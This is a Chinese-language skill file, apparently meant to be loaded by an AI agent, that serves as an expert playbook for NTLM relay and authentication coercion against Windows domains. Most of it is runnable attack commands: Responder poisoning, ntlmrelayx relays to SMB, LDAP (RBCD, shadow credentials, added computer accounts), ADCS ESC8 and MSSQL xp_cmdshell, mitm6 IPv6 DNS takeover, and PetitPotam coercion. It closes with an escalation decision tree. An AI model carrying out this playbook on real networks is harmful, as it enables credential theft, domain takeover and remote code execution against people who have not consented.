---
name: ntlm-relay-coercion
description: >-
  NTLM 中继与认证强制——捕获并中继 NTLM 认证经 SMB 提权时用。
category: system
layer: technique
tags: [technique, system, ntlm, relay, coercion]
---

# 技能：NTLM 中继与认证强制 — 专家攻击剧本

> **加载判据**：专家级 NTLM 中继与强制技术。

## 1. NTLM 中继基础

```
Victim          Attacker (relay)         Target
  │                 │                      │
  │── NTLM Auth ──→│                      │  (1) Victim authenticates (coerced/poisoned)
  │                 │── Forward Auth ─────→│  (2) Attacker relays to target
  │                 │←─ Challenge ──────── │  (3) Target sends challenge
  │←─ Challenge ────│                      │  (4) Attacker forwards challenge to victim
  │── Response ────→│                      │  (5) Victim computes response
  │                 │── Forward Response ─→│  (6) Attacker relays response to target
  │                 │←─ Authenticated! ────│  (7) Target accepts → attacker has session
```

### NTLMv1 与 NTLMv2

| 特性 | NTLMv1 | NTLMv2 |
|---|---|---|
| 安全性 | 弱（可破解为 NTLM hash） | 更强（但仍可中继） |
| 中继 | 是 | 是 |
| 破解为 hash | 是（彩虹表、crack.sh） | 仅离线暴力破解 |
| 降级 | 通过 Responder `--lm` 强制 | 现代 Windows 默认 |
## 2. 中继目标矩阵

| 目标协议 | 你能得到什么 | 默认要求签名？ | EPA/信道绑定？ |
|---|---|---|---|
| **SMB** | 命令执行（如果是管理员）、文件访问 | **DC：是**，工作站：否 | 否 |
| **LDAP** | ACL 修改、RBCD、shadow creds、添加计算机 | **DC：否**（协商） | 否（除非配置） |
| **LDAPS** | 与 LDAP 相同但加密 | 不适用 | **是**（信道绑定） |
| **HTTP (ADCS)** | 证书注册（ESC8） | 否 | 取决于配置 |
| **MSSQL** | SQL 查询、xp_cmdshell | 否 | 否 |
| **IMAP/SMTP** | 邮件访问 | 否 | 否 |
| **RPC** | 各种（ESC11 的 CA 注册） | 取决于情况 | 否 |

### 签名检查

```bash
# Check SMB signing on target
crackmapexec smb TARGET_IP --gen-relay-list relay_targets.txt
# 输出**未**强制要求 SMB 签名的主机

# Nmap SMB signing check
job_start(command="nmap -p 445 --script smb2-security-mode TARGET_RANGE", name="smb-signing-check")   # RAPIER: 后台扫描
```## 3. RESPONDER — 凭据捕获

### LLMNR/NBT-NS/WPAD/mDNS 投毒

```bash
# Start Responder (capture mode — don't relay, just capture hashes)
responder -I eth0 -dwP

# Analyze mode (passive, no poisoning)
responder -I eth0 -A

# 被投毒的关键协议：
# LLMNR (UDP 5355) — Link-Local Multicast Name Resolution
# NBT-NS (UDP 137)  — NetBIOS Name Service
# WPAD              — Web Proxy Auto-Discovery（代理配置）
# mDNS (UDP 5353)   — Multicast DNS
```

### Responder + 中继（不捕获，改为中继）

```bash
# 在 Responder 中禁用 HTTP 和 SMB 服务器（由 ntlmrelayx 处理它们）
# Edit /etc/responder/Responder.conf: set HTTP and SMB to Off

# Start Responder for poisoning only
responder -I eth0 -dwP

# Start ntlmrelayx for relay
ntlmrelayx.py -tf targets.txt -smb2support
```## 4. NTLMRELAYX — 中继执行

### 中继到 SMB（管理员执行）

```bash
# 在目标上执行命令（需要目标上的管理员权限）
ntlmrelayx.py -tf targets.txt -smb2support -c "whoami"

# Dump SAM hashes
ntlmrelayx.py -tf targets.txt -smb2support

# Interactive SOCKS proxy (maintain sessions)
ntlmrelayx.py -tf targets.txt -smb2support -socks
# Then: proxychains smbclient //TARGET/C$ -U DOMAIN/user
```

### 中继到 LDAP（ACL 修改）

```bash
# Automatic RBCD (delegate-access)
ntlmrelayx.py -t ldap://DC_IP --delegate-access -smb2support

# Escalate via shadow credentials
ntlmrelayx.py -t ldap://DC_IP --shadow-credentials -smb2support

# Add computer account
ntlmrelayx.py -t ldap://DC_IP --add-computer FAKE01 P@ss123 -smb2support

# Dump domain info
ntlmrelayx.py -t ldap://DC_IP -smb2support --dump-domain
```

### 中继到 ADCS HTTP（ESC8）

```bash
ntlmrelayx.py -t http://CA_HOST/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# 与强制配合，中继 DC 认证 → 获取 DC 证书
```

### 中继到 MSSQL

```bash
ntlmrelayx.py -t mssql://SQL_HOST -smb2support -q "SELECT system_user; EXEC xp_cmdshell 'whoami'"
```## 5. MITM6 — IPv6 DNS 接管

```bash
# mitm6 exploits IPv6 auto-configuration to become DNS server
mitm6 -d domain.com

# Combined with ntlmrelayx
ntlmrelayx.py -6 -t ldap://DC_IP -wh fake-wpad.domain.com --delegate-access -smb2support

# 流程：
# 1. mitm6 发送 DHCPv6 回复 → 受害者把攻击者当作 IPv6 DNS
# 2. Victim queries WPAD → attacker responds
# 3. NTLM auth triggered → relayed to LDAP
# 4. 在受害者的计算机上设置 RBCD 或 shadow credentials
```## 6. 跨协议中继

### SMB → LDAP

捕获 SMB 认证，中继到 LDAP（要求不强制 LDAP 签名）。

```bash
# 强制来自 DC 的 SMB 认证，中继到相同或不同 DC 上的 LDAP
ntlmrelayx.py -t ldap://DC02_IP --delegate-access -smb2support

# Trigger coercion (attacker receives SMB auth)
PetitPotam.py ATTACKER_IP DC01_IP
```

**限制**：如果源使用表明中继的 SMB 签名协商，则 SMB → LDAP 中继会失败。

### WebDAV → LDAP

来自工作站的 WebDAV 通过 HTTP 发送 NTLM → 中继到 LDAP（无签名问题）。

```bash
# WebDAV coercion sends HTTP-based NTLM (no SMB signing concern)
ntlmrelayx.py -t ldap://DC_IP --delegate-access -smb2support

# 通过 WebDAV 强制（工作站必须运行 WebClient 服务）
# 使用 @ATTACKER_PORT 格式强制 WebDAV
PetitPotam.py ATTACKER@80/test WORKSTATION_IP
```## 7. 基于 WebDAV 的强制

WebClient 服务（WebDAV）把 SMB 类型的强制转换为基于 HTTP 的 NTLM。

```bash
# 检查 WebClient 是否在运行（端口 80 监听或服务查询）
crackmapexec smb TARGET -u user -p pass -M webdav

# 启动 WebDAV 强制（来自工作站，而非服务器）
# 强制目标通过 HTTP 认证：
# 使用 UNC 路径格式：\\ATTACKER@PORT\share
```

**关键优势**：基于 HTTP 的 NTLM 规避了 SMB 签名要求。
## 8. NTLM 中继决策树

```
Want to relay NTLM authentication
│
├── What auth can you capture?
│   ├── Responder poisoning (passive, wait for queries)
│   ├── mitm6 (DHCPv6 DNS takeover, periodic)
│   └── Active coercion → load COERCION_METHODS.md
│
├── What target to relay to?
│   │
│   ├── Need code execution?
│   │   ├── SMB target without signing → ntlmrelayx to SMB (§4)
│   │   └── MSSQL target → ntlmrelayx to MSSQL + xp_cmdshell (§4)
│   │
│   ├── Need domain escalation?
│   │   ├── LDAP signing not enforced?
│   │   │   ├── Relay to LDAP → RBCD (§4)
│   │   │   ├── Relay to LDAP → shadow credentials (§4)
│   │   │   └── Relay to LDAP → add computer + delegate (§4)
│   │   └── LDAP signing enforced?
│   │       └── Relay to ADCS HTTP (ESC8) → certificate (§4)
│   │
│   └── Need certificate?
│       └── Relay to ADCS HTTP/RPC → ESC8/ESC11 (§4)
│
├── Source is SMB-based?
│   ├── Target is SMB → check signing (§2)
│   ├── Target is LDAP → may work (cross-protocol, §6)
│   └── Target is HTTP → works (cross-protocol)
│
├── Source is HTTP-based (WebDAV)?
│   └── Relay to any target (no signing issues, §6/§7)
│
└── Relay fails?
    ├── Check signing requirements (§2)
    ├── Check EPA/channel binding
    ├── Try cross-protocol (SMB → LDAP)
    └── Try WebDAV coercion (avoids SMB signing)
```
